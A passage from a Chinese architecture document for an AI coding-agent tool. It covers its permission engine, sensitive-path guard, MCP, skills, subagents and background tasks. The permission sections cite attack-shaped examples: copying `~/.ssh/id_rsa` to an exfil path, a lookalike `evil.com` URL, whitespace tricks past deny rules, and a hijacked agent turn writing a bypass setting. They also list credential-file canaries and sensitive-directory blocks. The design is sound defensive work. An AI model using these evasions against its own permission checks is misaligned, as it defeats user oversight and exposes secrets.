**动态选项**是审批面板独有：`suggested == null` 时隐去「本会话不再问」「永久允许」两项
——askOnly 路径下加任何 allow 都消不掉下次询问，显示出来就是骗人。

**规则持久化** `remember`：SESSION → `addSessionRule`；PROJECT → **必须先问 `denyingRule`**
（被 deny 遮蔽与写盘失败是两回事，`addPersistentRule` 对两者都返回 false），两条提示都走
ERROR 级别（「用户以为记下了、其实没有」必须显眼）。

**建议规则生成** `suggest`：所有出口过 `roundTripped`（`toDsl()` 重新 parse 逐字段 equals，
不一致就返回 null——与其让用户点了「永久允许」什么都没发生，不如这里就不给）。
UNKNOWN → `工具名(*)`（**绝不**把整串入参写成 pattern，payload 每次都变 → 反复弹窗 → 用户
转去开 BYPASS）；COMMAND → 前缀规则或整串字面量；路径 → **必须 `escapeGlob`**
（`report[2026].md` 里的 `[2026]` 会被读成字符类）；URL → `origin + ":*"`，**结尾 `/` 不能省**
（否则会一并命中 `https://docs.spring.io.evil.com/`）。

`commandPrefix` 两条硬约束：**前缀不得停在非字母数字字符上**（否则 `Bash(cp .:*)` 命中
`cp .ssh/id_rsa /tmp/exfil`）；首词在 `NO_PREFIX_COMMANDS`（44 个解释器/启动器/破坏性命令）
或含 `=` 时一律不给前缀。`SUBCOMMAND_REQUIRED`（22 个）只拒绝塌成裸程序名的
（`Bash(mvn test:*)` 可以、`Bash(mvn:*)` 不行——整个拉黑会把审批疲劳推到「一律选 BYPASS」）。

### 9.4 规则 DSL 与 permissions.json

DSL `工具名(内容模式)`，三形态按此顺序判别：

| 形态 | 语义 |
| --- | --- |
| `工具名` / `工具名(*)` | 该工具全部调用（`pattern == null`） |
| `工具名(字面量:*)` | **前缀匹配**，`:` 之前按原样比较、不再解释通配符 |
| 其余 | `pathTarget` 为真按 **glob**（`*` 单层、`**` 递归），否则整串相等 |

`parse` 非法一律返回 null（含**空括号**——那是非法 DSL 而不是「全部」），调用方 WARN 跳过、绝不抛。
前缀词边界：停在字母数字/`_` 上须整串相等或后接空格（`ls` 不授权 `lsof`）；停在分隔符上可直接接续。
**不做空白归一**（`rm  -rf /` 双空格不命中 `Bash(rm -rf /:*)`），所以「DSL 的 deny 是尽力而为，
真正的护栏是 `DangerousPaths`」。

两层配置：`~/.codetui/permissions.json` + `<root>/.codetui/permissions.json`，
顶层只认 `defaultMode` / `allow` / `ask` / `deny`。**合并而非覆盖**，deny 只增不减。

**项目层只能收紧，不能放宽**（三条关闭路径，因为这个文件 **agent 自己写得到**、又跟着仓库走）：

1. `defaultMode` **两层皆不接受 BYPASS**——认了它就多出两条不经人手的入口（一次被劫持的回合写
   一行 JSON，或者 clone 一个仓库）。
2. **项目层 allow 不得通配放行**：`toolName=="*"` / `pattern==null` / 路径目标上的全盘 glob。
   第三条不枚举写法而是拿 `COVERAGE_CANARIES`（`/etc/passwd`、`~/.ssh/id_rsa`、
   `~/.aws/credentials`）**真跑一遍匹配**——「glob 的等价写法穷举不完，行为探测才穷举得完」。
3. 项目层 `defaultMode` 只能比用户层严（PLAN 3 > DEFAULT 2 > ACCEPT_EDITS 1 > BYPASS 0）。

**重复键按整文件非法**（`STRICT_DUPLICATE_DETECTION`）：Jackson 默认末键胜出，人读文件看到一条
deny 在生效、运行时它并不存在。**读写两侧必须开同一套开关**——只开读侧更糟（读侧判非法丢全部规则，
写侧按末键胜出读成「正常」树、追加后原样重写，被覆盖的 deny **从文件里真正消失**且返回 true）。

`PermissionConfigWriter` 共用纪律：JSON 非法 → 返回 null，**原文件一个字节都不动**；只动目标数组；
append 幂等；remove **倒着删**（正着删会让紧邻重复项前移到已扫过的下标上）；进程内静态锁串行化。
原子写必须 `copyPosixPermissions`——「写 tmp 再 move」会让新文件权限来自 umask，
一个特意 `chmod 600` 的 permissions.json 回写一次就变 `rw-r--r--`，
而**这个文件本身就是授权**，每次「允许，永久」都悄悄放宽一次它自己的权限，方向正好是反的。
append 侧独有 `roundTrips` 校验（remove 刻意不做——那道校验只对写入方向成立，
删除是收窄方向，要求往返一致只会让「恰好不能往返的规则永远删不掉」）。

### 9.5 内置底线 `DangerousPaths`

判据是**路径结构**（「路径里有没有名为 `.ssh` 的一段」）而非家目录前缀，理由三条：
macOS firmlink 使 `toRealPath()` 实测不收敛、`~` 刻意不展开、别人的家目录本也不该随便动。
**恒按大小写不敏感比较**；刻意**不做**「启动探一次文件系统敏感性」——探测判错会静默削弱这层
不可绕过的护栏。

写检查链：密钥文件名 → 敏感目录段（`.ssh/.aws/.kube/.gnupg/.docker/keychains`）→ `.git` →
嵌套敏感文件 → 自动执行文件 → `.github/workflows` → shell 配置 → 自动执行目录 →
`.codetui`（除 memory/sessions/artifacts）→ 裸设备 → **兜底白名单** `isOutsideWritableRoots`。
白名单而非黑名单是刻意的：`/etc/sudoers`、`/usr/local/bin/git` 按名列不全，
但「agent 干活该往哪写」可穷举。

读检查：系统密钥路径 → 密钥文件名 → 秘密目录 → `.ssh` 里**非公钥白名单**的文件
（不按 `id_` 前缀判——`ssh-keygen -f ~/.ssh/deploy` 生成的私钥就叫 `deploy`）→
`.npmrc`/`.gitconfig`（装 authToken）→ host key → 嵌套敏感文件。

命令检查 `checkCommand`：`parseable=false` 时改用 `lenientSplit` 宽松拆分并把整条原串也扫一遍
——「对拆分器而言 0 段是正确的失败关闭，但对本层不是：本层跑在 allow 与模式默认之前，
返回 null 等于放行」。`isOverBroadRoot`（root 是文件系统根、或家目录的严格祖先如 `/Users`）
时不拿它做豁免，启动时 `overBroadRootNotice` **必须打一行提示**——过宽时判定变严格，
不说明原因表现出来就是「这程序今天怎么老弹窗」，**静默变严格与静默失效同样糟**。

`BashCommandSplitter` 的「拆不动就问」：不可拆分构造（`$( `` <( >( ${`）、引号内出现分隔符、
引号不配对 → `parseable=false`。**分隔符清单与不可拆分构造清单各只有一份**
（曾各存一份并已漂移出 `${` 一处分歧，有一致性测试钉着）。漂移方向是固定的：
更严格的组件跑在决策顺序更后面，于是永远轮不到它。

白名单是「首词能不能定性整段」而非「这个程序平时危不危险」：`find`/`rg`/`env`/`file` 因有逃逸口
不收；`git branch`/`git remote` 整个移出只读集（实测三种绕过）。`pathArguments` 对 `--opt=value`
取 `=` 之后那半（同一动作两种拼法，只拦住一种等于没拦）。

---

## 10. MCP

`McpRegistry.init(root, listener, permissionEngine)` → `McpConfigLoader` → `McpTransportFactory`
→ `McpClientManager`；运行期启停回写走 `McpConfigWriter`。

### 10.1 配置到工具可用

1. `McpConfigLoader.loadAll(root)` 读两层 `mcp.json`（项目级同名项覆盖用户级，**连来源层与回写
   目标一并换成项目级**）。`load` 与 `loadAll` 唯一差别：后者**保留 `enabled:false`** 供 `/mcp` 列出。
   - `type` 省略即 `stdio`；`http` 与 `streamable-http` 两种拼写都认；`sse` 与未知 type WARN 跳过。
   - `url` 必须过 `isAbsoluteHttpUrl`——**不能只靠 `URI.create` 抛异常**（`URI.create("foo")`
     并不抛，拿去构造 transport 会在连接期才炸出难懂的错）。
   - headers 值经 `EnvInterpolator`，**引用了未定义变量 → 整条 server 跳过**
     （带着 `${X}` 去请求只会换来一个看不懂的 401）。
2. `McpTransportFactory.create` 是**加新传输的唯一分型点**。HTTP 必须把 baseUri 与 endpoint
   **拆成两段**：把整个 `https://h/mcp` 当 baseUri 传，SDK 会再拼一个默认 `/mcp`，
   实际请求打到 `/mcp/mcp`。`headerCustomizer` 抽成独立方法是为了**能单测**——真机冒烟证明不了它：
   实测 Context7 在 initialize 阶段不校验 API key，headers 全丢它照样返回 200。
3. `McpClientManager.connectDetailed`：**server 逻辑名塞进 clientInfo 的 title**，
   `discoverTools` 再读回来作前缀。工具名 `mcp__<server>__<tool>`。
   `listTools` 失败只 WARN + 返回空表（逐 client guard，刻意不用 `SyncMcpToolCallbackProvider`
   的聚合 flatMap，它一处失败会带崩全部）。每个 server 只建**一个**共享 `McpSyncClient`
   （JSON-RPC id 多路复用，故并行子 agent 同时调同一 server 安全）。
4. `McpRegistry.decorate(raw)` 与内置工具**完全同构**的三层链。构造器
   `requireNonNull(permissionEngine, "漏传等于 MCP 工具全线无权限层")`。运行期 `/mcp` 启用的
   server 也走这里，故权限层**不能**改成「装配期一次性包装」。

MCP 工具在 `ToolRegistry` 里**永远是 UNKNOWN**，判定目标是整串入参 → 模式默认落兜底 ASK
（PLAN 下 DENY），建议规则只给 `工具名(*)`。

#### 从派发快照到实际请求

以浏览器服务 `deferred`、文档服务 `direct` 为例，以下只列 `tools` 变化，不是会话消息正文：

```text
首包       内置 + 文档工具 + toolSearchTool
搜索响应   ["mcp__chrome_devtools__take_screenshot"]
下一包     内置 + 文档工具 + toolSearchTool + mcp__chrome_devtools__take_screenshot
新用户回合 内置 + 文档工具 + toolSearchTool（按当前配置重新取快照）
```

1. `McpRegistry.toolGroups()` 只复制启用、非隐藏且已有工具的服务。`ToolDispatch.resolve` 汇合各来源，按[统一加载规则](#通用工具加载与搜索)形成派发清单。`Deferred` 仅携带候选和授权检查，不直接执行检索。
2. `McpDiscoveryAdvisor` 扩展官方 `ToolSearchToolCallingAdvisor`。父类只索引候选，每轮选择后补回常驻项。同批猜名不能提前执行。非 JSON 错误只从引用解析视图剔除，模型仍收到原始调用 ID 和错误。
3. `Names` 保留完整注册名，向 Lucene 提供分词后的操作和服务名。非精确搜索按配置使用 Lucene、`VectorToolIndex` 或 RRF 融合。`toolSearch.maxResults` 默认 5，主子派发均传递配置上限。`SemanticSearch.Scope` 首次需要时才建 `SimpleVectorStore`。
4. `McpDiscoveryAdvisor.Factory` 为各派发创建独立索引。主回合在流终止时释放，子任务在 `finally` 关闭；语义服务状态、冷却和文本向量缓存共享，授权集合不共享。模型侧名称 `toolSearchTool` 对应权限和 Hooks 名称 `ToolSearch`。返回命中、追加定义和执行时均需防止失效回调被复用。
5. `CodingAgent.toolCosts()` 估算当前清单，`searchStatus()` 仅在搜索可用时返回状态。`/context` 的候选估算不并入状态栏占比或压缩阈值。配置与数据传输边界见[工具搜索指南](guide/tool-search.md)，历史实验见[路线图](../ROADMAP.md)。

### 10.2 启动与 reload 共用的后台并行连接

`connectInBackground(条目集合)`：`min(n,8)` daemon 线程池、`runAsync` **刻意不 join**、立即返回
（启动入口 `connectEnabledInParallel` 与 reload 都调它，连接池收进 `connectPools` 列表——
reload 与启动重叠时 close 能一并 shutdownNow）。可以不等的依据是主 agent 每回合重新快照
`ToolDispatch.resolve(...)` 所需的服务目录；而等它连完的代价是实测的（一个远程 server 5~8 秒，那几秒屏幕是空的）。

`publishStartupResult` 是唯一发布点，**丢弃检查都在 `synchronized(this)` 内**，分两层：
普适两道（`writebackOrphaned`：`closed` 为真 → 当场 `closeQuietly` 不写回，不查就是漏孤儿
子进程；`entries.get(name) != e` → 该 Entry 已被 reload 替换/移除，写回要么是孤儿、要么拿旧
配置的产物冒充新配置的）+ 本路径专属一道（`!e.enabled` → 用户在连接在飞期间禁用了它，写回
等于把禁用悄悄复活——**只对启动/reload 发起的连接成立**，enable 路径发起时 `e.enabled`
本来就是 false，查它等于全部误伤，见 `writebackOrphaned` 的 javadoc）。这里靠「写回时复查意图」
而**不是**去争 `toggleLock`（那会让 `/mcp` 面板操作卡好几秒）。无论走哪条路 `connecting`
都递减，归零时回调 `onMcpReady`。

### 10.3 运行期启停与 reload

**锁序：`toggleLock` 外、`this` 内。** 连接（秒级阻塞）留在 `this` 锁外，不挡 `servers()` 读。

- `enable`：连接 → 回写 `enabled:true`（**连接失败也回写**，用户意图是启用，下次启动自动重试）。
  写回前过 `writebackOrphaned`（enable 在飞时条目被 reload 替换或进程退出，写回就是孤儿）。
- `disable`：`this` 内摘 client/tools/enabled（下回合快照即不含）→ 锁外起 daemon 线程优雅关 → 回写。
- `reload()`（`/reload` 与 `/mcp` 面板 `r` 键）：diff 持 `toggleLock`（毫秒级，防与启停交错
  重复关同一 client）——按名字分四类：**新增**入表、enabled 则后台连接；**删除**摘工具
  关连接移出表；**同名配置变**（record equals，含 enabled 意图）换 Entry 重连，在飞旧连接的
  迟到写回被替换守卫丢弃；**未变**原样保留（已连接的不闪断）。diff 比较的是「装载时配置 vs
  文件现值」，所以 `/mcp` toggle 回写失败时运行期选择不会被 reload 打掉。秒级连接在两把锁外
  走 `connectInBackground`。测试接缝：显式列表重载 `reload(List)`（同 `initForTest` 理由）。
- `servers()` 的状态判定**顺序要紧**：`connecting` 必须排在 FAILED 之前，
  否则启动头几秒会一律显示成「连接失败」——那是在报一个还没发生的错。
- `close()`：**`closed` 必须先置位、再收集**——反过来会留一个窗口，那一瞬间连上的 client
  既不在收集名单里、又因 closed 未置位而被写进 entry，成了孤儿子进程。
  `closeAll` 总预算 **2000ms 硬限**，到点就走（「不卡退出」优先于「保证优雅清理」）。

`McpConfigWriter` 与 `PermissionConfigWriter` 的三点差异：tmp 文件名固定 `.tmp`（无随机后缀）、
无静态锁、无 `copyPosixPermissions`。

---

## 11. 技能

`ReloadableSkillTool`（工具名 `Skill`）→ `SkillCatalog` → `SkillToolFactory` → 库 `SkillsFunction`。

**发现**：六层，加载顺序即优先级（同名后勝ち）：`~/.claude/skills/` → `~/.agents/skills/` →
`~/.codetui/skills/` → `<root>/.claude/skills/` → `<root>/.agents/skills/` → `<root>/.codetui/skills/`
（原则：**项目 > 用户，自有 > 兼容**）。`.claude`/`.agents` 四层是兼容 skills.sh 生态安装命令
（`npx skills add` 等）的落点——它们按检测到的 agent 定向写目录、不写 `.codetui`，且版本行为漂移
（实测本机只落 `~/.claude/skills`，`~/.agents` 仅剩锁文件），故两个约定都得读；同一技能多处安装
由 name 去重（本类 `LinkedHashMap` 后勝ち），清单与工具出自**同一份胜者表**。
每层直接调 `Skills.loadDirectory(精确层目录)`（已核实 `loadResource` 会对每个 Resource 调 `getFile()`
当**目录**遍历，它期望技能根目录而非单个 `SKILL.md`）。格式 `<层>/<技能名>/SKILL.md`，
frontmatter 至少 name + description。目录不存在的层静默跳过；某层抛异常只跳过该层。
**刻意无内置层**——技能应由使用者放文件即安装。

**构建**（`SkillToolFactory`）：从去重后的胜者表**直接**建工具，**不**把层目录再喂给库 Builder——
两条实测的坑：① 库 `uniqueByName` 是**先注册者胜**，六层按用户层在前喂进去，同名技能的工具描述与
调用都会落到**用户级**，与清单（后勝ち）、「项目 > 用户」相反（2026-12-14 前的真 bug）；②
`loadDirectory` 递归，按胜者目录重读会把技能目录下**嵌套的** `SKILL.md` 一并装回（被禁用的子技能随父目录漏回）。
库 `Builder.build()` 的实质是 `FunctionToolCallback.builder("Skill", new SkillsFunction(map)).description(模板).inputType(SkillsInput.class)`，
全是 public 面，只有 `TOOL_DESCRIPTION_TEMPLATE` 是 private——工厂抄了一份逐字副本，
`SkillToolFactoryTest.templateMatchesUpstream` 反射比对原件、`equivalentToLibraryBuilder` 断言产物与 Builder 逐字相等
（升级库改了模板 → 直接红）。只读一次盘、`basePath` 不丢。

**注入两条路**：自动路是 `Skill` 工具**描述**里的 `<available_skills>` 清单（系统提示只有一句
「动手前先看 Skill 工具描述里的清单」）；手动路 `/skill` 由 `CodingAgent.injectSkill` 在发送**前**
真调那个被 `ToolEventCallback` 装饰过的**同一个实例**（使事件与返回值和自动路径一致），
拼成 `<skill_instruction>正文</skill_instruction>\n\n原文`。任一环节失败降级为不注入、不阻断本轮。

**热重载**：`ReloadableSkillTool` 是**实例恒定、内部可换**的代理。可行依据是 Spring AI 的
`DefaultToolCallingManager.resolveToolDefinitions` **每次请求**都逐个现调 `getToolDefinition()`
——所以 `reload()` 后下一次请求就看到新清单，不必重建任何 `ChatClient`。
用 `volatile Snapshot(infos, delegate, definition, disabled)` **整体原子替换**，读侧永不看到「新列表 + 旧 delegate」。

**启用 / 禁用**（`/skills` 面板，2026-12）：禁用名单落 `<root>/.codetui/skills.json`
（`SkillEnablementStore`，仅项目级；只记禁用项、坏文件 WARN + 按全部启用 + 原文件不动、写失败仅本次运行生效）。
禁用项在**装载期**就被 `SkillCatalog` 排除出胜者表里的「启用子集」——模型看到的描述里没有它、
delegate 的技能表里也没有它（模型侧零残留，上下文随之下沉）；清单侧仍列出（`SkillInfo.enabled=false`），
面板才能把它再启用。`SkillToggleResult(applied, persisted)` 跨 seam 回传（同 `McpRegistry.ToggleResult`）。
代理 `call` 另有一道拦截：名字在当前禁用集里就返回「已被用户禁用，不要重试」——只为「回合中途被禁用
（本次请求的描述里还有它）」与「`-c` 恢复的旧会话里模型凭记忆去调」兜底；入参解析失败原样转发 delegate。
`CodingAgent.injectSkill` 发送前守卫 `isDisabled`：已禁用则不注入、**也不调工具**（否则 delegate 回的
「Skill not found」会被包进 `<skill_instruction>`）；View 侧 `guardDisabledSkill` 在取走挂载时现查清单打 notice
（普通发送 / `/queue` / 出队三处共用；不能缓存打开面板时的判断——用户可能禁用后又启用，挂载刻意不随禁用而丢，
但 🎯 标签会改口「已禁用，发送时不会加载」）。切换**同步**跑在 UI 线程（`/reload` 本就是同步全扫），
**无忙碌闸门**（不摘连接不碰在飞调用）；`/reload` 重扫不复活禁用项（loader 每次从 store 现取）。
`reloadableSkill` 进了 `decoratedList`，**子 agent 与主 agent 共用同一实例**，启停对两边同时生效。

**始终注册、支持从零**：`SkillsTool.build()` 零技能会抛 `At least one skill must be configured`，
而不注册的话 `/reload` 就永远加载不出「第一个」技能，所以零技能时退化成 `emptyDelegate()`
（名仍为 `Skill`，清单写「(当前无可用技能)」，调用返回提示告诉用户往哪放文件）；**全部禁用**同样退化，
但调用提示分开说「已全部被禁用，可在 /skills 启用」（不说成目录为空）。代价是零技能时上下文多一个空工具。

`skills()` 也走可重载源实时取：`/skills` 面板看到的是**完整**清单（含禁用项）、`/skill` 选择器只列启用项
（`CodeTuiView.enabledSkills()` 过滤）、模型看到的是启用子集——三者同源。
`reloadableSkill` 进了 `decoratedList`，因此**子 agent 也能用 `Skill`**。

---

## 12. 子 agent

工具 `Task` / `ParallelTasks`（`SubagentTool`，经 `ReloadableSubagentTool` 实例恒定代理挂载）→
`SubagentRunner` → `SubagentCatalog` / `SubagentLoader` / `SubagentSpec`。

**定义加载** `SubagentCatalog.load(root)`：先装内置、再扫六层自定义目录（LinkedHashMap 插入序即覆盖序，
内置必须最先入 map，否则覆盖失效）。内置来自 `SubagentLoader.loadBuiltins()` 读 4 个 classpath 资源
`/agents/{general-purpose,explore,plan,bash}.md`，用库 `MarkdownParser` 解 frontmatter
（`name` / `description` / `tools`→allow / `disallowedTools`→deny / `model` / `skills`）+ 正文→systemPrompt，
不走容错（坏即程序缺陷，装配期爆炸）。自定义是**六层目录发现**，与技能侧 `SkillCatalog` 同层序同原则
（**项目 > 用户，自有 > 兼容**）：`~/.claude/agents/` → `~/.agents/agents/` → `~/.codetui/agents/` →
`<root>/.claude/agents/` → `<root>/.agents/agents/` → `<root>/.codetui/agents/`（自有层最高优先级，可随仓库
版本化）。文件形态是平铺单文件 `<层>/<名>.md`，name 以 frontmatter 为准；同层按文件名字典序装载（roster
行序跨 reload 不漂移）。加载顺序即优先级，同名后层覆盖——六层任何一层都可覆盖内置同名（`parse(uri)` 的
`file:` 能力从此有了调用方）。坏文件（IO/解析抛/缺 name/缺 description）只跳过该文件并记 warnings，
不炸整体；层目录不存在静默跳过。

**热重载**：`Task` / `ParallelTasks` 的描述 roster 与路由 map 都保存在 `SubagentTool` 实例里。
为保留目录中已装饰的回调，使用 `ReloadableSubagentTool` 代理（同 `ReloadableSkillTool`
论证：引擎每次请求现调 `getToolDefinition()`，原子换 delegate 即换 roster + 路由，无需重建 ChatClient；
装饰链包在代理外层且只包一次）。`SubagentReloader.reload()` **单次** `SubagentCatalog.load` 喂双代理
（Task 与 ParallelTasks 必须出自同一快照，否则出现「Task 认识 x 而 ParallelTasks 不认识」的双快照分歧）；
构造体首行即首次 reload，装配期 delegate 已有全量 specs。`/reload`（`CodingAgent.reloadSkills`）联动重扫
六层目录，`CodeTuiView.reloadSkills` 把 `subagentsSummary()` 的「子 agent：共 M 个（内置 B · 自定义文件 N，
跳过 K 个坏文件…）」摘要行打在技能行后（桩路径未装配协调者时返回空串、整行跳过）。
`/agents` 则经 `SubmitHandler.agents()` 取 `SubagentReloader.agents()`（`lastLoaded.infos()`——
`AgentInfo` 含来源层标签与 tools/model 投影，同名覆盖后跟随胜者）。条目行由 `CodeTuiView.agentRow`
（纯函数）按终端宽度六级降级（描述首句 → 模型 → 工具清单截前 2 → 标签 → 极窄截名），任何窗口下
每条恒一行不折行——scrollback 出口软折行的续行顶格会打穿列对齐；deny 脚注 `denyFootnote` 同理
超宽截断。

内置四个的工具约束：`general-purpose` deny `AskUserQuestionTool, TodoWrite`（前者无问询，后者内容被 UI 丢弃）；
`explore` / `plan` allow `Read, Grep, Glob`；`bash` allow `Bash, BashOutput, KillShell`。

**工具集隔离**：生产路径由 `SubagentRunner.planFor` 将预设范围与子任务 allow/deny 取交集，再交给 `ToolDispatch.resolve`。非空 allow 点名的获准工具直接提供，`hidden` 和 deny 优先。后台任务通过 `ToolDispatch.intersect` 对照入队和出队两份清单，同名重连不能沿用旧回调授权。详见[从派发快照到实际请求](#从派发快照到实际请求)。

**系统提示**每次派发现拼：`spec.systemPrompt()` + `AGENTS.md` 项目指令 +
`PermissionModePrompt.forSubagent(modeSupplier.get())`（仅 PLAN 非空）+ 恒定 `ARTIFACT_GUIDANCE`。
`modeSupplier` 是 `permissionEngine::mode`，**刻意用 Supplier 而非值**，Shift+Tab 切档下一次委派生效。

**模型路由** `resolveSelection`：`spec.model()` 空则 `registry.activeRequestSelection()`（跟随当前
激活）；非空按是否含 `:` 分派——`"provider:modelId"` 走 `registry.requestSelection(providerId, modelId)`
精确跨家路由，裸 `"modelId"` 走 `registry.requestSelection(modelId)` 宽松匹配首个持有者；两个重载
找不到 owner 都抛 `IllegalArgumentException`（2026-09-09 前是 bug：两分支殊途同归，跨 provider
modelId 被静默按当前激活模型跑掉，见 `bf1371a5`/`e0ef2d35`）。

**按次覆盖入口** `SubagentTool.SubagentCall.model`（`Task`/`ParallelTasks` 可选入参，
`ParallelCall` 每个子任务独立设置）：`modelOverride()` 空白视为 null；非 null 时
`function()`/`batchFunction()` 用 `spec.withModel(override)` 算出 `effectiveSpec`（新
`SubagentSpec` 实例，只这次委派用，不改任何持久状态）再喂给 `resolveSelection`。
工具描述里带模型 roster（`AgentTools` 装配时传 `registry.allModels()`）供主 agent 选择，
且明确写了「只在用户明确要求时用；网络/流式瞬态故障不是换模型的理由」（真实误用案例
见 `f693608e`）。

**展示标签** `SubagentRunner.requestedModelLabel(spec)`：派发前（可能还没真正解析）就能
确定的展示用标签，不解析不抛异常——`spec.model()` 空则拼 `active().id()+":"+activeModelId()`，
非空原样返回。前台经 `onSubagentStarted` 落进 `ConversationState.SubtaskView.model`，
后台经 `onBackgroundTaskStarted` 落进 `BackgroundView.model`——两条路径各自独立实现，
历史上后台这条曾经漏掉（`a13f06fd` 只接了前台，`b64d10ba` 补后台）。

**两个不同的「桥」别混**：

| 桥 | 类 | 做什么 |
| --- | --- | --- |
| 传输桥 | `RetryingChatModel` | 把阻塞 `call` 桥成 `stream` + `MessageAggregator` 聚合（代理网关非流式端点有分钟级坏窗口）。5 次尝试、500ms 指数退避封顶 4s，瞬态判据与红线见 [ADR](adr/subagent-streaming-bridge.md#7-参数与判据)。**必须转发 `getOptions()`**，漏了会导致 options 不是 `ToolCallingChatOptions` → `ToolCallingAdvisor` 整个跳过 → 子 agent 静默丢全部工具 |
| UI 事件桥 | `toolContext` 携 `turnId=parentTurnId` + `taskId` | 由 `ToolEventCallback` 读出上报，TUI 据 taskId 缩进。**子 agent 的 assistant token 不回传**，回主 agent 的只有最终文本 |

不挂 `SessionMemory` advisor → 子 agent 上下文独立。失败时 `describe(ex)` 把 cause 链摊平
（去相邻重复、封顶 5 层）包成 `SubagentFailedException`——工具异常处理器只把 `getMessage()` 交回
模型，而 SDK 顶层 message 往往笼统。

**并行 `runAll`**：**回合级局部**线程池，容量 `min(N, CODETUI_SUBAGENT_CONCURRENCY)`（默认 4，钳 [1,32]），
`invokeAll` 后 `finally` 立即 `shutdownNow`。结果按**入参顺序**返回，单条失败在该位置返回
`失败：<msg>`。`parentTurnId` **显式传入闭包**，子线程绝不读 ThreadLocal。

池按 turn 注册进 `poolsByTurn`（一个回合可多次 `ParallelTasks`，故是 `Set`）。
`cancelTurn(turnId)` 逐个 `shutdownNow`、**立即返回不 awaitTermination**，与 Reactor 的
`Disposable` 组合成复合 Disposable，Esc 一次同时拆两边。串行 `run()` 无池、**无法强制打断**，
靠出站净化 + busy 闸门兜底。

**在飞计数刻意分两个**：`inFlight`（前台，喂 UI busy 闸门）与 `backgroundInFlight`
（后台，只供面板与退出清理）。混在一起就会「只要有后台任务在跑就挡住新回合」= 后台化白做。

`SubagentTool.batchFunction` 的失败隔离与单任务**有意不同**：单任务遇未知 type **抛异常**，
批量则把该条降级成失败文本、不抛。

> `SubagentSpec.skills` 被解析但**当前无消费方**（`effectiveSystemPrompt` 没读它），是为
> 「按 spec 预挂载技能」预留的字段；子 agent 现有的技能能力来自工具集里的 `Skill`
> 工具（模型按需自调用）。已在 `SubagentSpec` javadoc 上标注，含实现该功能的入手点。

---

## 13. 后台任务

`SubagentTool`(run_in_background) / `TaskOutput` / `ListTasks` → `background/` 包 7 个类。

**派发** `SubagentRunner.runInBackground`（**绝不抛异常**）：快照 `backgroundPool`（不重读 volatile，
否则拒绝理由会说反）→ `backgroundClosed` 时**连 register 都不做**（不登记就不会留下停在 RUNNING
的幽灵条目）→ `register` 拿 taskId → 发 started → `pool.execute`。
`RejectedExecutionException` 时：递减计数、`kill(taskId)` 标 **KILLED**（不是 FAILED——KILLED
不可送达，绝不会被自动送给模型，因为它根本没跑）、按 `isShutdown()` 区分「池已关」与「队列已满」
两句话、**补发 finished**（不补则 UI 那条永远停在 RUNNING）。
UI 记 FAILED 与注册表记 KILLED 刻意不一致：前者给人看，后者给模型。

**执行体**：`toolContext` 传 `turnId=-1L`（无归属回合，塞真 turnId 会被迟到过滤丢弃）+ `taskId`
+ **`backgroundTaskId`**（权限层判「是否后台」的唯一判据，见 [9.3](#93-从判定到审批面板)）。
catch `Throwable`（Error 也兜，否则池线程静默死亡、任务永停 RUNNING）。

**状态机** `BackgroundTask`：`RUNNING → DONE | FAILED | KILLED`，`deliverable() = DONE || FAILED`。
刻意是可变类而非 record，刻意不记时间（耗时由 UI 镜像承载，避免第二个真相源）。
`BackgroundTaskRegistry` 全部方法 `synchronized`，容量 64，淘汰按登记序找**第一个已结束**的，
**运行中永不淘汰**；**不落盘、不跨进程**。`markConsumed` 的返回值是两条取回路径的**互斥闸**。

**三个终止语义严格分开**：

| 方法 | 场景 | 做法 |
| --- | --- | --- |
| `restartBackground()` | `/clear` | **先换新池再 shutdownNow 旧池**，清 `backgroundClosed`，不 await。只关不建会让此后每次派发永久落进 rejected，而模型读到「等在跑的任务完成后重试」就会永远等 |
| `shutdownBackground()` | `/exit` | 先置 `backgroundClosed` 再 `shutdownNow` + `awaitTermination(2s)` |
| — | — | `CodeTuiView` 退出时**只**调 `shutdownBackground`，绝不先调 `killAll`（否则 await 等在一个空池上 0ms 返回） |

**结果取回两条路，互斥**：

- **`TaskOutput` 工具**：`block=true` 时轮询 200ms，上限 `CODETUI_TASK_OUTPUT_TIMEOUT_SECONDS`
  默认 300 钳 [1,3600]，超时返回「仍在运行」而非失败。**有未送达插话就提前收工**
  （`interjectionPending` 是必填构造参数）——这一等跑在主 agent 工具线程上，
  期间不发模型调用，而模型调用是插话唯一送达点，不让路则「后台」二字被 `block=true` 抵消。
  查无此 id 时**三件事都说**（可能来自已结束进程、可能是被淘汰的已结束记录、外加当前清单）。
- **空闲自动送达**：`CodeTuiView.deliverBackgroundResults()` 在每个空闲 UI 批里调，
  **先判闸门再取列表**（取列表会顺手落盘）。**submit 抛异常时不标记已消费**
  （标记就等于丢结果），下一批重试。

**失控刹车** `BackgroundNotifier`：连续自动回合 ≤ `DEFAULT_MAX_CONSECUTIVE=3`，
任何真实用户输入归零（挂在**提交**上而非按键上，挂按键则一个方向键就松开刹车）。
三个前置条件都在 `consecutive++` **之前**，否则空转批几秒就把额度耗光。
多任务**合并成一条**通知。

**限幅** `TaskResultStore`：`completedBackgroundTasks()` 是后台结果进入会话的**唯一入口**，
限幅放这里绕不过去。超 `DEFAULT_MAX_CHARS=4000` 则完整正文落 `.codetui/artifacts/task-<id>.txt`
+ 返回前 4000 字 + 路径说明。**落盘失败不抛**，降级纯截断并如实说明「截断之外的内容已丢失」——
给一个取不回的路径比不给更糟。

**措辞单一出处** `BackgroundDigest`：`/continue` 注入、`ListTasks`、`TaskOutput` 查无此 id 三条路共用。
`forContinue` 只列会造成重复劳动的两格（RUNNING、DONE 未消费），FAILED/KILLED 一个字不提
（`/continue` 本意就是把没做完的接着做，重派正是想要的结果）。空快照返回**自条件句**
（「若你在历史里看到过…」）——`-c` 恢复后注册表必然是空的而历史里还留着 taskId。

`ListTasks` 存在的理由：`/compact` 会把 `Task` 返回值里的 id 压掉，此后模型再也查不了自己派了什么。

---

## 14. 回合中插话

链路：`CodeTuiView.submissionRoute` → `onSubmit.interject(text)` → `Interjections.offer` →
`InterjectingChatModel.inject(prompt)` 在**下一次模型调用**时 `drainForInjection` →
追加一条 `UserMessage(InterjectionText.wrap(raw))` → 锁外 `fireDelivered(原文)` →
转成 `listener.onUserMessage` 打进 scrollback。

**路由三态**由**一次原子快照** `submissionSnapshot()` 决定：非忙且无在飞子 agent → `DISPATCH`；
有活跃回合且无技能挂载 → `INTERJECT`；否则 → `QUEUE`。每个条件都有理由：压缩中、以及回合已被
Esc 取消只剩子 agent 收尾（state 已 IDLE 但 busy 仍 true）都不会再调模型，插话进去会一直躺着；
